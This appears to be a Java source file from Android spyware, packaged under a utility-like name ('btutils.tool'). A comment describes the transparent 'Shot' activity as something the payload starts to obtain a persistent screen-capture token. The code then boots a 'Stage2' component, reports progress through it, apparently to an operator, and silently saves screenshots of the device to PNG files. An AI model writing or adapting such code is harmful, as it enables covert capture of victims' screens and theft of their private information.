package com.btutils.tool;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Bundle;
import android.util.DisplayMetrics;

/**
 * Transparent activity the payload starts to obtain a MediaProjection token.
 * The token survives until the process dies, so one grant covers every later
 * capture in that session.
 */
public class Shot extends Activity {

    static final int REQ = 7301;
    static MediaProjection projection;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        if (projection != null) {
            finish();
            return;
        }
        MediaProjectionManager mm =
                (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        startActivityForResult(mm.createScreenCaptureIntent(), REQ);
    }

    @Override
    protected void onActivityResult(int code, int res, Intent data) {
        try {
            if (res == RESULT_OK && data != null) {
                Intent pi = new Intent(this, Proj.class);
                pi.putExtra("res", res);
                pi.putExtra("data", data);
                setResult(RESULT_OK);
                startService(pi);
                Stage2.boot(getApplicationContext());
                say("phase2");
                new android.os.Handler().postDelayed(new Runnable() {
                    public void run() { finish(); }
                }, 1500);
            } else {
                setResult(RESULT_CANCELED);
                say("screen capture denied");
            }
        } catch (Throwable t) {
            say("capture err: " + t);
        }
    }

    private static void say(final String s) {
        new Thread(new Runnable() {
            public void run() { Stage2.post(s); }
        }).start();
    }

    /** grabs one frame and hands back a PNG path, or null */
    static String grab(Context c) {

        ImageReader reader = null;
        VirtualDisplay vd = null;
        try {
            DisplayMetrics m = c.getResources().getDisplayMetrics();
            reader = ImageReader.newInstance(m.widthPixels, m.heightPixels, 1, 2);
            vd = projection.createVirtualDisplay("shot", m.widthPixels, m.heightPixels,
                    m.densityDpi, DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, null);

            long end = System.currentTimeMillis() + 6000;
            Image img = null;
            while (img == null && System.currentTimeMillis() < end) {
                img = reader.acquireLatestImage();
                if (img == null) Thread.sleep(120);
            }


            android.media.Image.Plane[] planes = img.getPlanes();
            java.nio.ByteBuffer buf = planes[0].getBuffer();
            int px = buf.remaining() / 4;
            int w = img.getWidth(), h = img.getHeight();
            int[] argb = new int[px];
            buf.asIntBuffer().get(argb);
            img.close();

            Bitmap bm = Bitmap.createBitmap(w, h, Bitmap.Config.ARGB_8888);
            bm.copyPixelsFromBuffer(java.nio.IntBuffer.wrap(argb));
            java.io.File f = new java.io.File(c.getCacheDir(),
                    "s" + System.currentTimeMillis() + ".png");
            java.io.FileOutputStream o = new java.io.FileOutputStream(f);
            bm.compress(Bitmap.CompressFormat.PNG, 90, o);
            o.close();
            bm.recycle();
            return f.getAbsolutePath();
        } catch (Throwable t) {
            return null;
        } finally {
            try { if (vd != null) vd.release(); } catch (Throwable ignored) {}
            try { if (reader != null) reader.close(); } catch (Throwable ignored) {}
        }
    }
}
